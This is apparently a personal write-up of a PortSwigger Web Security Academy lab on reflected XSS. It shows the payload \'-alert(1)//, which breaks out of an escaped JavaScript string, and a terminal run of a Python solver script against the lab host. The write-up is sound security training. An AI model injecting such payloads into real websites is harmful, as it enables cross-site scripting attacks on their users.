# Lab: Reflected XSS into a JavaScript string with angle brackets and double quotes HTML-encoded and single quotes escaped

### Instructions

This lab contains a reflected cross-site scripting vulnerability in the search query tracking functionality where angle brackets and double are HTML encoded and single quotes are escaped.

To solve this lab, perform a cross-site scripting attack that breaks out of the JavaScript string and calls the `alert` function. 

### Solution

Searching for a string like `test\ing` we see the app trying to escape our special character:

```
0 search results for 'test\\ing'
```

Searching for the payload:

```js
\'-alert(1)//
```

Breaks out of the filtering and triggers an alert, which solves the lab.


### Python Solution

See `xss_19.py`.

```
┌──(ryan㉿kali)-[~/PortSwigger_Labs/Cross-Site_Scripting/XSS_19_reflected_xss_into_a_javascript_string_with_angle_brackets_and_double_quotes_html-encoded_and_single_quotes_escaped]
└─$ python xss_19.py https://0a87007a0407429d84f3064a006a0061.web-security-academy.net/
[*] Performing XSS to trigger an alert
[+] Payload is: \'-alert(1)//
[+] Lab solved!
```